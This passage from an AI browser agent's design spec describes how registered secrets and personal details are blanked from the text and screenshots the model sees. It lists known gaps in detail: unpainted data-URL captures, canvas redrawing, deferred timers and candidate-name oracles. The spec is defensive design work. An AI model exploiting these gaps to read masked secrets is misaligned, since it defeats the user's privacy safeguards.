country. The rule applies only when the value holds at least 7 digits.

**The forms.** The looser match applies to the value as written and JSON-escaped, where the escapes `\n`, `\r`, `\t`
and the no-break space's escape (a backslash, then `u00a0`) count as whitespace. A percent-encoded form matches with a
space as `%20` or `+` and the hex digits in either case. The base64 and shell-escaped forms are matched exactly as
written, since case folding breaks base64; a detail inside base64 is caught only in the case it was registered in.

**The minimum length, and what a false hit costs** (proposed). A `detail` is at least 6 characters after normalisation,
not 8. `Ann Lee` is 7, and a detail is meant to match ordinary text, so the floor's reason for a `mask` entry (a short
value occurs by chance) does not apply in the same way. What a false hit costs:

- The model reads `[REDACTED:FULL_NAME]` where the text held someone else with that name, or a street that shares a
  name with one in the person's address. The output is corrupted for that span only.
- A task that needs the model to read the detail fails: "check the delivery address on this order" shows the model only
  the marker. That is what the kind is for. The person's own turn can carry the value with ruling 39's "send as is";
  a page's text has no such flag.
- A one-word value (no whitespace and no digit: a surname alone, a city) blanks every occurrence on every page. The
  form allows it, says so in one line, and suggests the full form.

The hit rate on real pages is measured in the build PR, on captured page text with synthetic common names and
addresses, as ruling 39's patterns are measured on real output; the floor of 6 stays provisional until then (the
coordinator's call).

**Where it is matched.** Every crossing "The scrub as built" lists, with two exceptions, and each covers only text the
page itself supplied. A page-started model request (`FETCH_LLM` and the stream port) and an error answered to a page
(`forPage`) skip `detail` entries. The page composed every message of its own request and holds the text of its own
error, so scrubbing a detail there hides nothing from the page. Text the worker adds to a run a page started (a fetch
made with the person's cookies, a tool result from another tab, in a run the worker hosts) is the worker's, not the
page's, and is scrubbed of details as of any entry. A detail the worker hands a page inside an answer's `data` is
outside the scrub already ("Known limits" of "The scrub as built"), so the skip adds no route of its own. Scrubbing it
would also give an approved page a cheap way to confirm a guess: it sends a candidate name, and the model it drives
repeats the marker. For a high-entropy `mask` value that oracle is the known limit already stated; a name or an address
is cheap to guess, so for those it becomes a real leak. The turn the person sends is scrubbed of details as of any entry
(ruling 39).

**Use by handle.** A `detail` is filled by name with the handle mechanism ("Shape" above): the run is granted entries
by name, and the model holds a handle with no data in it. What differs from a `use` secret:

- **The sink is a page field, not a background fetch.** `type` takes a handle for the whole value of a field
  (`{ handle: "HOME_ADDRESS" }`). The worker writes the value; the model's arguments, the step's display and both
  exports show `[detail: HOME_ADDRESS]`.
- **The scope is an origin**: the origin of the frame that owns the field, not the top page's. The first fill of an
  entry on that origin in a run asks, and the card names the entry and the origin. A field in a cross-origin frame
  asks for that frame's origin, and the card shows both the frame's origin and the top page's. A policy can allow it
  after that (`docs/spec/POLICIES.md`). A `use` secret's path, method and header scope do not apply.
- **No `echoes` refusal.** A page that shows the detail back (an order's confirmation) is the normal case. The scrub
  blanks it on the way to the model, so nothing is refused.
- **Ruling 30's exemption does not apply.** That exemption covers a password-class field holding what the run typed.
  A detail is scrubbed by value wherever it is read, whoever wrote it, so the field the run filled reads back as the
  marker.
- **Parts.** An address form has separate fields (street, city, postcode). Each part is its own entry
  (`HOME_STREET`, `HOME_CITY`, `HOME_POSTCODE`); the registry has no structured detail. A part under 6 characters (a
  4-digit postcode) can be filled by handle but is not scrubbed.
- **Not in the first build:** a handle inside longer text (a letter signed with `FULL_NAME`). It would make every typed
  text a sink, and it stays open.

**Masked in screenshots, `look` and `locate`.** Ruling 30's channel mask blanks a held FIELD. A detail is any rendered
text, so the mask finds it in the page first. For each capture:

1. **Find.** The content script, in its isolated world, walks the text nodes of the document, its same-origin frames and
   its open shadow roots. It groups them by their nearest block-level ancestor (a computed `display` that is not an
   inline one) and joins each group's text in DOM order. It runs the looser match over each joined text and turns each
   match into a `Range`, which may span several text nodes. It takes the range's `getClientRects()`. An `input`'s or a
   `textarea`'s value is matched alone, and its rectangle is the element's box.
2. **Capture**, through the path the tool uses today.
3. **Find again**, and paint the union of both reads' rectangles opaque, padded by 2 CSS pixels and scaled by the
   capture's device pixel ratio and zoom. The painting is done on the captured bitmap, in the worker or the offscreen
   document, before the model, the store or an export sees it. Nothing is painted in the page, which could observe or
   undo it. Two reads that disagree still give the union, and the run log records a `secrets`/`mask-moved` mechanic.
4. The painted image is the one the run keeps, so the sidebar and both exports show what the model saw. The raw capture
   is never stored.

**A capture that reaches the page.** One does: `CAPTURE_TAB` (`page-relay.ts`, `background.ts`) answers an approved
page with a capture of its own tab, so it can crop to an element, and a page-hosted run's tool can return a capture to
the page. The rule is keyed on who receives the bitmap and on the origin of the document captured, never on which tab
it was or who started the run:

- a capture whose bitmap reaches a page, of a document of the SAME origin as that page: not painted for `detail`
  entries. The page's origin can draw and read that document's text already, so painting hides nothing, and a painted
  rectangle would be the oracle the text skip removes (the page draws candidate names and reads which were painted). A
  second tab of the same origin falls here too;
- a capture whose bitmap reaches a page, of a document of ANOTHER origin: painted;
- a capture that never reaches a page (a run the worker hosts, a model backend, the store, an export): painted.

The origin compared is the captured tab's top document's. A same-origin page holding a cross-origin frame gets the
frame's text painted, since the page cannot read that frame.

A full-page capture taken in tiles gets the two reads for each tile. `locate`'s text answer and the accessibility tree a
CDP read returns are text crossings, scrubbed with the looser match. A closed shadow root and a cross-origin frame are
read only through CDP's piercing DOM read, when CDP is attached; otherwise their text is not masked. The walk's bound
(proposed): 4 MiB of text. Past it, the capture is refused with one line naming the reason, never sent unmasked.

**Gaps**, stated plainly:

- **Text that is not text in the DOM**: an image, a canvas, a video frame, a PDF rendered by the viewer, and CSS
  generated content (`::before`, `::after`). There is no OCR, so none of these is masked.
- **Text split across blocks**: a match spans inline elements (`<b>Ann</b> Lee`) but never two blocks (two table cells,
  two `div`s). Text that CSS reorders (`order`, `direction`, absolute positioning) is matched in DOM order, not in the
  order it is drawn. `text-transform` changes only case, which the match folds.
- **It filters; it detects nothing.** Only registered details are blanked. A name the person did not register, a first
  name alone when the full name is registered, and a detail that was transformed (initials, reversed, encoded) all
  reach the model.
- **Text drawn only between the two reads** (an animation, a marquee, a value that blinks in): neither read sees it,
  and the capture does.
- **A site that controls a second origin.** An approved site that also controls the other origin (its own second
  domain, in a frame or in another tab) can draw candidate names there and read the painted rectangles from the
  capture it receives. Painting stays the rule; this residual is stated, not closed.
- **Layout leaks a little.** A painted rectangle has the width of the text it covers.

**Registered secrets in screenshots (ruling 134, Shane, 2026-11-29; not built).** The scrub keeps a registered value out
of every TEXT the model reads, and a screenshot of a page that shows the value hands it over as pixels: in bench's
pilot, both models read a registered key off `look`'s capture in 19 of 20 runs. This section paints those values out of
a capture. It covers what is registered today, a registry `use` entry and the config's secrets (`SECRET_KEYS`), in the
forms the scrub matches (`registrySubs`, `scrubSecrets`: as written, JSON-escaped, percent-encoded, base64,
shell-escaped), 8 bytes and up, matched exactly as the scrub matches them. It does not cover `detail` entries, a kind
not built; when it is, the `detail` section's looser match plugs into the same steps. `src/sw/shot-mask.ts` today paints
only the extension's own UI.

**The steps, for each capture.** The `detail` design's four steps, reordered so text is matched before any geometry
(step 1). **The matcher is a parameter** of the find: given the texts, it returns hits as offsets, and the walk, the
geometry and the paint do not know what it matches. This slice passes the scrub's exact forms; the `detail` kind's
looser match plugs in later with no change to the walk (and brings its block grouping with it, inside its matcher).

1. **Find.** The content script, in its isolated world, walks the text nodes of the top document, its same-origin frames
   (through `contentDocument`) and its open shadow roots in DOM order and joins their text, with no layout and no style
   read. The content script runs in the top frame only (`content_scripts` has no `all_frames`), so a cross-origin frame
   is not walked in this slice. Each `input`'s and `textarea`'s value is a text of its own, whose rectangle is the
   element's box. The texts go to the worker, which runs the matcher over them and answers each hit as (text, start,
   end), with no value and no name: no registered value or name ever enters a renderer (ruling 134, point 5). Only then
   is geometry computed, for the hits alone: each becomes a `Range` (which may span several text nodes) and its
   `getClientRects()`, and a rectangle outside the captured area is dropped. A hit with no rectangle at all (text in a
   `script` or `style` element, under `display: none`) is dropped, is not painted and is not counted in the line.
   Nothing is filtered by visibility before the match: a value scrolled out of view is matched and dropped at the
   geometry step, so the cost of what is drawn is paid only for hits. No block grouping: the `detail` design groups by
   block so a looser match cannot join unrelated text, and for an exact form of 8 bytes and up a join across blocks is
   no risk, so a value split over two cells is found and painted (painting more is harmless). This closes part of the
   "split across blocks" gap for a secret.
2. **Capture**, through the path the tool uses today.
3. **Find again.** The content script keeps every text the first read sent (the joined document text and each `input`'s
   and `textarea`'s value) and compares the second read's with them, all of them. Unchanged (the common case), it sends
   "same", and computes rectangles again for the first read's hits; the text crosses once per capture. Changed, it sends
   the text again and the worker matches it again. Then paint the union of both reads' rectangles opaque (`MASK_FILL`),
   padded by 2 CSS pixels and scaled by the capture's device pixel ratio and zoom, on the captured bitmap in the worker,
   before the model, a vision or grounding model, the store or an export sees it. Nothing is painted in the page. Two
   reads that disagree still give the union, and the run log records a `secrets`/`mask-moved` mechanic.
4. The painted image is the one the run keeps (the sidebar, both exports, a pointer), so they show what the model saw.
   The raw capture is never stored.

It reuses the two reads the extension's UI mask already takes around every worker capture (`workerShot`,
worker-vision.ts: `SHOT_RECTS` with `watch: "begin"`, the capture, `watch: "end"`, then `maskShot`): the text rects ride
in the same answers, and `maskShot` paints them with the UI's. A painted secret does not count toward
`MASK_REFUSE_SHARE`, which is about the extension's own UI covering the page.

**Every capture path, by enumeration** (the first slice's list, each a row in the tests):

| Path | Where it is taken | Who receives the bitmap | Painted |
| --- | --- | --- | --- |
| `look` in a run whose vision is the worker's (it built the run, or was handed it) | `workerShot` | the model, or the reader model | yes |
| `locate`, same | `workerShot` | the grounding or reader model, or the model | yes |
| the verify after click, type, wait and `navigate`, and the ring-back verify after a CDP click or type, same | `workerShot` | the model or the reader; the step's feedback image | yes |
| `answer`'s media crops, same | `workerShot` | the run's answer: the completion card, the sidebar, both exports | yes |
| `python_exec`'s `image`, same | `workerShot` | the Python sandbox | yes |
| a full-page capture's tiles, same | `workerShot`, once per tile | as the tool that asked | yes, each tile with its own two reads |
| the measuring capture `geo.view()` holds for up to 2 s | `workerShot` | the next capture of the same call | yes, when taken |
| `ml.screenshot`, `ml.lookTool`, `ml.locateTool`, `ml.pythonExec`'s image, a page-hosted run's tools and verifies, and the same members called by an exec in the page's main world | `CAPTURE_TAB` in background.ts, relayed from the page | the page's own script (and in a page-built run the model through the page's loop) | no, same origin ("A capture that reaches the page") |
| `CAPTURE_TAB` with no `sender.tab` | background.ts:1484, a raw `captureVisibleTab` with no own-tab check | no sender exists | removed in slice 1: refused (ruling 134, point 3) |
| `tab.screenshot`, the session command (the chat page's peek, a row's menu, the phone over the hub with the `screen` scope) | `captureOwnTab` | the person, on an extension page or a paired phone | no: it is the person's own view (ruling 134, point 2) |

**`CAPTURE_TAB` has one sender.** `pageCapture` (page-geometry.ts:290) sends it through the page relay: the page's main
world posts on its channel to the content script, which sends it to the worker. An isolated exec cannot send it: its kit
(`isolated-kit.ts`, bundled as `isolated-kit.gen.ts`) holds no capture, which the slice's enumeration test asserts. So
the worker cannot tell a page's own `ml.screenshot` from one an exec of a worker-built run calls in the page's main
world, and it needs to: both bitmaps arrive in the page's main world, where the page's script reads them, so the
same-origin rule applies to both. What reaches the model from such an exec is its result, which is text (a data URL as a
string, clipped and scrubbed), never an image the model sees. A future route that gives the model a capture from code
the worker serves takes it with `workerShot`, painted, never through `CAPTURE_TAB`; no mark the page relays can claim
otherwise, since a page can post whatever a relayed message carries.

**Can an unpainted capture become an image a model sees?** One route does. An exec of a worker-driven run calls the
page's `ml.screenshot` in the main world (or `ml.screenshot(el)`, cropped to an element) and returns the data URL as
text. The step's pointer keeps up to 12,000 characters of it (`UI_OUT_CAP`): not a whole viewport, but an element crop
fits (a line of text is a few KB of PNG), and a script can return a larger one in pieces over several calls; a
`python_exec` cell reads the pointer (`ml.dereference`), decodes the base64 and draws it; the figure is the cell's
`image`, which reaches the model inline, the reader through `verify`, and `look` through `@tool:<id>`. Unpainted. Every
other route was checked and is closed: `look`'s `@tool:` pointer takes only a step whose tool returned an `image`
(`resolveLookPointer`, agent-loop.ts), and `exec` returns none; `python_exec`'s own `image` argument takes a selector,
`@pt:` or `@box:` and is shot by `workerShot` in a worker-driven run (painted); `answer`'s media comes from the worker's
crop or a step's own output (`@tool:<id>:out`, shown to the person); Python has no capture of its own. **Rule: refused
at the source, by the worker.** The worker dispatched every main-world exec of a run it drives, so it knows when one is
in flight on a tab. While one is, a `CAPTURE_TAB` from that tab is refused with one line: "Take a screenshot with
`look`, which masks registered secrets." A flag the exec wrapper set in the main world would not be the rule: the same
script can post the relay's capture request itself. The wrapper may also refuse the page's capture members while the
exec runs, only to give the script the same line sooner. Two costs, stated: the page's own script is refused a capture
for as long as that exec runs; and a script that leaves a timer behind to capture after the exec returns, and reads its
stash in a later exec, is not stopped, deliberately, the same residual as drawing the DOM into a canvas. What this does
not close, stated: code the model writes can draw the page's DOM into a canvas itself (no capture involved) and hand
Python the pixels; that is the model transforming text it read, the same gap. Rows: while an exec of a worker-driven run
is in flight on a tab, a `CAPTURE_TAB` posted from that tab's relay directly (not through `ml.screenshot`) is refused
with the line; a capture left on a timer that fires after the exec returns is the stated gap, a row asserting it is not
refused; the page's own `ml.screenshot` outside any exec still returns its capture; `look` at an exec's `@tool:` pointer
is refused as "not an image"; and an enumeration row lists every producer of a step's `image` (look, locate,
python_exec's figure, the verifies, a file's drawn pages) and fails on a new one, so a new route is classified before it
ships.

Every worker capture goes through `workerShot`, so the first slice is one insertion point plus the rows above. A test
enumerates the capture primitives' call sites (`captureOwnTab`, `cdpScreenshot`, a bare `captureVisibleTab`) and fails
on one this table does not list, the way `tests/redteam.test.js` enumerates `HANDLE_MAP`.

**A capture that reaches the page.** The `detail` section's rule holds for a secret, keyed on who receives the bitmap
and the captured document's origin:

- a capture whose bitmap reaches a page, of a document of the SAME origin as that page: not painted. The page can read
  its own document's text already, so painting hides nothing from it. The oracle the `detail` section names is worse for
  a secret: a page could draw a list of candidate passwords and read which were painted, and a registered value can be
  as short as 8 bytes. A page-built run falls here: its capture reaches the page, and its model reads what the page gave
  it. The page could have put that text in the model's prompt anyway.
- a capture whose bitmap reaches a page, of a document of ANOTHER origin: painted. In this slice that is no case at all:
  `CAPTURE_TAB` shoots the page's own tab, and a cross-origin frame inside it is not walked (step 1). So today, and
  after slice 1, a page's own capture (`ml.screenshot` and the rest) shows a cross-origin frame's pixels unpainted, a
  registered value it draws included, though the page cannot read that frame's DOM. The CDP slice walks those frames;
  then the rule paints them, and the residual the `detail` section states becomes sharper for a secret: a site that
  controls the frame's origin too can draw candidates there and read the painted rectangles, a dictionary oracle for a
  short registered value. Stated, not closed (ruling 134, point 4).
- a capture that never reaches a page: painted.

**The bound and the failures.**

- The walk's bound: 16 million characters of joined text (inputs' values included), counted as the walk goes, which
  stops at the bound. Past it, the capture is refused with one line naming the reason, never sent unmasked. From the
  table below: on the largest real page measured, the HTML standard's single page, a capture pays about 77 ms per
  million characters (two walks in the isolated world at about 34 ms each, one send at about 9 ms), about 400 ms for its
  4.7 million, and at that rate the bound caps the worst case near 1.2 s. The fit over every page is lower (65 ms per
  million); the HTML standard is the figure nearest the bound. The `detail` design's 4 MiB guess would have refused `look` on the HTML
  standard. 16 million is about three times the largest real page; a page past it is an endless feed or a generated
  dump, where refusing costs little.
- A content script that answers with an error, or does not answer within `SHOT_RECTS_MS`: the capture is refused, as the
  UI mask refuses it today.
- No content script in the tab (the answer "Receiving end does not exist": the PDF viewer, `chrome://` pages, the Web
  Store, another extension's page): the UI mask reads this as "nothing of ours to paint". For a secret it is "nothing
  could be read", and the capture goes through unmasked with a `secrets`/`mask-unread` mechanic in the run log. That is
  a stated gap, the same as the PDF viewer's. Refusing instead would end `look` on every PDF.
- With nothing registered and no config secret, no text is sent and nothing is painted.

**Gaps**, the `detail` section's as written, each true of a secret too:

- Text that is not DOM text: an image, a canvas, a video frame, a PDF in the viewer, CSS generated content. No OCR.
- Text CSS reorders (`order`, `direction`, absolute positioning) is matched in DOM order, not drawn order. A value
  contiguous in DOM order is found across blocks (step 1); one the page splits with other text between is not.
- It filters and detects nothing: an unregistered key, or a registered value drawn transformed (cut, reversed, in a form
  the scrub does not match), reaches the model.
- Text drawn only between the two reads.
- A site that controls a second origin (above).
- Layout leaks a little: a painted rectangle has the width of the text it covers, which for a secret is close to its
  length.

Two more for this slice:

- **A closed shadow root and a cross-origin frame** are not walked: the content script runs in the top frame only. CDP's
  piercing DOM read covers them in a later slice, when CDP is attached. A worker capture of a page holding such a frame
  paints nothing in it.
- **Under a compromised renderer, an oracle.** The hits' offsets go back to the content script so it can take their
  rectangles, so a renderer an attacker controls learns which of its own strings are registered: it can draw a
  dictionary of candidates and read which came back as hits. It learns no value it did not already hold. This needs the
  renderer compromised; a page's script alone never sees the content script's isolated world.
- **A value shown masked by the page** (`input type=password`, a field drawn as dots) is not in the pixels, and painting
  its box is harmless. A page that shows a value in an `input` of another type is matched by its value.

**What is painted, and what the model is told (Shane, 2026-11-29).**

- **In the box.** Each hit's rectangle is filled solid. Where the rectangle is large enough for legible text, the text
  scrub's marker `[REDACTED:<NAME>]` (never a fake) is drawn on that fill, inside the same rectangle, sized to fit it,
  so `locate`'s coordinates and the page's layout in the image do not move. A smaller rectangle gets the plain fill. The
  threshold is 12 CSS pixels (`MARKER_MIN_PX`; the coordinator's ruling, 2026-11-30, on the misread definition fixed
  before the data): the marker is drawn only where it fits at that size or larger (the parameters below). Bench's marker
  notebook, pending merge: at 12 px, 0 wrong names and 0 garbled separators in 60 runs over two models; at 9 px, 0 wrong
  names and 10 garbled separators in 60. Only the worker draws the marker, and only the worker knows the name: the content script sends
  texts and rectangles and never learns a name (ruling 134, point 5).
- **The painter's parameters** (fixed here, so bench's legibility measurement draws what ships). All sizes are CSS
  pixels, scaled by the capture's device pixel ratio and zoom when painted.
  - Font: KaTeX SansSerif Bold (`KaTeX_SansSerif-Bold.woff2`, already shipped in `dist/fonts`, 12 KB, every glyph the
    marker uses: `[`, `]`, `:`, `_`, A–Z, 0–9). The worker loads it once as a `FontFace` into its own font set and draws
    with `<s>px "wml-mask"`. Not `system-ui`: in the worker's `OffscreenCanvas` it resolves to the platform's UI font
    (SF Pro on macOS, Segoe UI on Windows, whatever fontconfig picks on Linux), so the same capture would draw different
    pixels on each, and bench's number would hold for one platform only. If the service worker cannot load a `FontFace`
    (to be confirmed by slice 1's first test), the fallback is `bold <s>px sans-serif`, and bench's run is repeated with
    it.
  - Colour: black (`#000`) on `MASK_FILL` (`#808080`), not white. Black on that grey is a contrast ratio of 5.3:1; white
    is 3.9:1, under WCAG's 4.5:1 for text. `MASK_FILL` stays, since it is the UI mask's fill too.
  - Fit: the marker is drawn at the largest whole size `s` from the minimum to 24 for which the box `ceil(1.25·s) + 4`
    tall and the marker's measured width `+ 8` wide fits inside the rectangle; it is centred in the rectangle, which is
    filled whole. 24 caps a marker in a huge heading, which needs no bigger letters to be read.
  - Minimum: `s = 12` (`MARKER_MIN_PX`, ruled 2026-11-30). Below it, the rectangle gets the plain fill.
  - A hit whose `Range` gives several rectangles (a value wrapped over two lines) fills them all, and draws the marker
    once, in the widest rectangle it fits. It is one area in the line's count.
  - Bench's placeholder is taken except for the font (shipped, not `system-ui`) and the colour (black, not white), each
    for the reason above. The weight is the font's bold; `600` has no other face to select.
- **The line.** Every tool result that carries a painted capture gets one line, written by the worker after the capture:
  `[N areas of the screenshot painted over (NAME ×2, OTHER ×1)]`, each name with its count of painted areas, names
  sorted. A capture that painted nothing adds no line. The same line goes into the prompt of the vision model behind
  `look` and `locate` (the reader and the grounding model), beside the image it is given. It costs about 15 tokens on a
  capture that painted, and 0 otherwise; PROMPT_BUDGET.md gets the row.
- **The marker in the image is not a statement.** A page can draw the text `[REDACTED:PLUG_PASSWORD]` itself, in its own
  pixels, and the model reads it the same. The worker's line is the only trusted statement of what was painted: a marker
  in the image with no line, or more markers than the line counts, is the page's drawing. The views draw no pill from an
  image. Row: a page that draws a forged marker gets no line, and a page that draws one beside a real painted value gets
  a line counting only the real one.

**Rows (e4 writes them, failing first).** A registered value in each of: a text node, a value split across inline
elements, a value split across two blocks with nothing between, an `input`, a `textarea`, a same-origin frame, an open
shadow root, a full-page capture's second tile, each encoded form, a config secret. Each on every painted row of the
table, asserting the stored and exported image is the painted one, no raw capture is kept, and the result's line counts
it by name. A large rectangle carries the drawn marker; a small one the plain fill. A page that draws a forged marker
gets no line; beside a real one, the line counts only the real one. The vision model's prompt carries the line. The
page-reached rows: a page-relayed capture of the same origin unpainted; an exec of a worker-built run calling
`ml.screenshot` in the main world returns text to the model, never an image; an isolated exec has no capture (the kit
holds none); `CAPTURE_TAB` with no `sender.tab` is refused. A value in a `script` or `style` element or under `display:
none` is not painted and not counted in the line. A value in a cross-origin frame: the stated gap, a row asserting
today's unpainted capture so the CDP slice turns it. The failures: an error refuses, a timeout refuses, the bound
refuses, no content script logs `mask-unread`. The content script never receives a value or a name (assert the message
shapes). A value drawn only between the reads is the stated gap, a row that passes because it is not painted. A row's
page fixture never carries the value or the name in its URL or title: the model's context carries both, so a row would
pass or fail on that and not on the paint (bench's finding: pass an index).

**Measurement: what the walk costs** (2026-11-29; the runs, the fits and the cost model are the notebook
[`screenshot-walk.ipynb`](../../notebooks/secrets/screenshot-walk.ipynb)).
Chromium 151.0.7922.34, Apple M5 Pro, 24 GB, macOS, a 1280×800 viewport; each figure the median of 5 fresh loads, after
load and one animation frame. `whatwg` (the HTML standard's single page) and `wiki` (a long article) are real saved
pages; the others are generated. Times in ms. T_walk, T_match, the style columns and T_rects are in the page's main
world; T_ship and T_same are a content script in its isolated world, sending to an extension service worker.

| Page | Elements | Text nodes | Text chars | T_walk | T_match (5 forms) | T_group_style (every block) | T_style_hits_only | T_rects | T_ship (send, reply) | T_same (re-walk + compare) | Compare alone |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| whatwg | 341,346 | 399,236 | 4,725,334 | 83.3 | 6.8 | 133.7 | 0.2 | 6.0 | 46.4 | 174.9 | 0.7 |
| wiki | 16,796 | 15,841 | 192,383 | 3.7 | 0.2 | 6.5 | 0.1 | 2.9 | 2.7 | 5.0 | ~0 |
| code view (generated) | 60,007 | 84,001 | 507,647 | 10.7 | 0.5 | 19.5 | 0.1 | 24.1 | 3.6 | 29.3 | 0.1 |
| table 20k × 10 (generated) | 220,007 | 200,001 | 3,710,983 | 41.0 | 4.1 | 130.6 | 0.1 | 550.8 | 25.1 | 77.3 | 0.3 |
| 2,000 open shadow roots (generated) | 12,008 | 10,002 | 430,764 | 2.7 | 0.5 | 5.0 | 0.0 | 3.5 | 2.4 | 3.7 | ~0 |
| same-origin frame, long document (generated) | 6,014 | 9,005 | 930,671 | 1.8 | 0.9 | 4.1 | 0.1 | 0.9 | 3.2 | 2.3 | 0.1 |

What it says:
- The walk grows with the text: on the HTML standard about 18 ms per million characters in the main world and about 34
  in the isolated world a content script runs in. A straight line through every page fits only roughly (R² about 0.9):
  the walk also pays per node, so a page of many short nodes sits above it. The match is cheap (7 ms for 4.7 million
  characters).
- Grouping every text node by block costs 1.6 to 3.2 times the walk (315,173 style reads on whatwg). Grouping only around
  a hit costs under 0.2 ms. The exact match groups nothing (step 1); the `detail` matcher groups around its candidates
  only, which is the cheap column.
- Sending the text costs about 8 to 9 ms per million characters. A stringify-and-clone proxy in the page measured a third to
  an eighth of that and is not a stand-in.
- The second read's compare is under 1 ms; the second read costs its walk. The text crossed once on every page measured.
- T_rects on the table (551 ms) is a forced re-layout: the measurement planted the hits by changing text, which dirtied
  layout, and the first `getClientRects` paid for 200,000 cells. On an unchanged page the rectangles cost 1 to 24 ms. A
  page that changes between the reads pays a layout the capture would pay anyway.

**Open points, as ruled** (ruling 134, coordinator, 2026-11-29).
1. What the model is told: Shane's design, above.
2. `tab.screenshot`, the peek: not painted, on an extension page or a paired phone; it is the person's own view.
3. `CAPTURE_TAB` with no `sender.tab`: removed in slice 1 and refused. Its one sender, `pageCapture`, is relayed from
   the page's main world, so `sender.tab` is always set. (An earlier report named the isolated exec kit as a second
   sender; it is not one: the kit holds no capture.)
4. A cross-origin frame's paint as an oracle for a short secret: stated, not closed.
5. The worker matches. No registered value or name enters a renderer. Not the prefilter. Its limit, the oracle under a
   compromised renderer, is in the gaps.

**A session secret: a second registration origin** (rulings 96, the question card, and 97, the session secret: Shane,
2026-11-20, in the coordinator's session, numbered in the plan by #2077; [`SHELL_INTERACTIVE.md`](SHELL_INTERACTIVE.md),
"A masked answer"). An entry has an origin as well as a kind. `settings`
is the person in Settings, kept in `ml_secret_registry`. `session` is the harness at run time: the answer to a masked
card (a `getpass()` in a cell). A `session` entry is kind `mask`. It is kept with ruling 30's page values in
`chrome.storage.session`, never on disk, and is removed when its session is deleted or archived, and in any case when
the browser closes. It shares ruling 30's bound of 256 values a session and the same fail-closed rule at the bound. The
answers to #2066's open items:

- **The name.** A generated one, `ASKED_SECRET_<n>`, numbered within the session. The card offers an optional name
  field, checked against `[A-Z0-9_]{1,40}`. The prompt's text is never the name: the program wrote it.
- **"Save to the store"** is offered on the card as a box that starts unticked: "Also keep in the store as <name>",
  with ruling 32's kinds to choose from and `mask` first. Ticking it is a registration by the person, whose entry then
  has origin `settings`. It is offered only where values are entered (ruling 33: the renderer the extension hosts).
- **Where a masked card is answered.** In the first build, only in the renderer the extension hosts, for the same reason
  ruling 33 gives. A remote host (the web build, the phone) shows the card and says the answer is typed on the computer.
  A value crossing devices gets its own ruling. This narrows #2066's flow, which lets any host answer.
- **`ml.sh`'s stdin answered by the person** registers under the same origin when the person answers in the card's
  masked box. The host cannot tell a password prompt, so the card offers the masked box as a toggle.
- **Under 8 characters**, a `session` answer is not registered (the floor), and the card says so in one line.
- **What is not promised** is #2066's: the cell holds the plaintext.

**`send` and scripted answers by name** (#2066, open for this spec). `send <id> secret:<NAME>` and a scripted rule that
names an entry are allowed only for an entry that keeps its value (`use` or `detail`); a `mask` entry has none. A `use`
entry goes only to a masked prompt, and a `detail` goes to any prompt. Each use asks the person: the card names the
entry, the call and the prompt's text. A policy for one entry and one program may allow it later. The residual is the
same as for `getpass`: the cell that receives the value holds it in plaintext, and the model's next cell can read the
variable. A handle that reaches code the model wrote is a channel the handles slice has to close. Until then, this is
the case where "never read" is weakest, and the card says so. A STORED secret's handle on `ml.sh` stdin (slice 1) stays
open.

**The other specs.** The agent's notes and `lib/` (FILE_ATTACHMENTS.md, both ideas of 2026-11-22) hold what the model
wrote, which it wrote from what it saw, already scrubbed. A detail the model never saw cannot be in them, so they add
no path. Reading them back crosses the `/files` read scrub, which applies `detail` entries with the rest.

**Rows e3 will need**, by name:

- `detail-case-and-space`: `ANN`, a newline and `lee` match `Ann Lee`; `Joann Leeds` does not match `Ann Lee`.
- `detail-replaces-original-span`: the replacement covers the original text, its case and whitespace included.
- `detail-phone-separators`: each separator form of one number matches; a run of the same digits inside a longer
  digit run does not.
- `detail-variant`: a variant is matched under its entry's name; a fifth variant is refused.
- `detail-floor`: a 5-character detail is refused at registration; a one-word detail is accepted with the warning.
- `detail-not-on-page-request`: a page-started request holding a registered name reaches the backend unchanged, and an
  error to the page holding it is not marked (no oracle).
- `detail-worker-text-in-page-run`: in a run a page started, a tool result the worker built from another tab and a
  fetch made with the person's cookies are scrubbed of a registered name.
- `detail-capture-to-page`: a page's `CAPTURE_TAB` of its own tab, and a capture of a second tab of the same origin
  returned to it, come back with no `detail` painted; a capture of another origin's tab returned to the page, a
  cross-origin frame inside a same-origin capture, and every capture that reaches no page are painted.
- `detail-handle-fill`: `type` with a handle fills the field; the arguments, display and exports show
  `[detail: <NAME>]`; reading the field back gives the marker.
- `detail-handle-origin-asks`: the first fill on an origin asks; a field in a cross-origin frame asks for the frame's
  origin and the card shows both origins; a page cannot start a fill.
- `detail-screenshot-painted`: a page with the name in one text node, in `<b>Ann</b> Lee` and in an input is captured
  with all three rectangles painted. The stored image is the painted one.
- `detail-screenshot-moved`: a page that moves the text between the two reads gets the union painted and a
  `mask-moved` record.
- `detail-screenshot-bound`: a page past the walk's bound gets the capture refused, never sent unmasked.
- `detail-gaps-stated`: the name in an image, in a canvas, in `::before` content, split across two cells, inside a
  Japanese sentence with no spaces, and drawn only between the two reads is NOT masked; a page that controls a second
  origin drawn in a frame reads which candidates were painted (the stated residual). These rows pin the stated gaps,
  so a change to them is seen.
- `session-secret-registered-before-resume`: a `getpass` answer is scrubbed from the cell's next output, and is gone
  with the session.
- `session-secret-remote-refused`: a masked card answered from a remote host is refused.
- `send-by-name`: `secret:<NAME>` on a `mask` entry is refused; on a `use` entry to a plain prompt it is refused; on a
  masked prompt it asks.

### The inbox item names three kinds (ruling 94)

**The ruling** (Shane, 2026-11-20). Ruling 33's inbox item says what the store is for, in the three kinds. The text,
for whoever builds the item. Each line is one sentence or two that a person reads at a glance:

- **Use, never read**: a password or an API key. The model puts it where it belongs, by name, and never sees it.
- **Never read**: a token the model could come across where it works, in a file, a command's output or a process list.
  It is blanked wherever it turns up, and the model cannot use it.
- **Blank before the model sees it**: your full name, your address, a phone number. Blanked in text and in screenshots
  of pages, and filled into a form by name when you allow it.

One line below them gives the limits: "Not caught: a value changed before it is shown (cut, reversed, or encoded in an unusual way),
text inside an image, and a value shorter than 8 characters (6 for a personal detail)."

The three lines replace the form's two-type text in ruling 33 ("The form"), and the form's type choice lists the three
in this order with "Never read" (`mask`) preselected. The kinds' names in the code (`use`, `mask`, `detail`) are not
shown to the person.

### A redacted value written back to its own file is restored (rulings 100 and 101)

**The rulings** (Shane, 2026-11-22, in the coordinator's session). 100: a `[REDACTED:<NAME>]` marker in a write to a
path P expands back to the real value only if P currently holds that value, checked at write time with nothing stored
between calls. A marker written anywhere else stays literal. No gate and no ask. 101: the `*` mask of the file reader
(`RangedReader.read`, so Python's `/files` mount and `ml.fs`) becomes a per-secret FAKE VALUE of the same length,
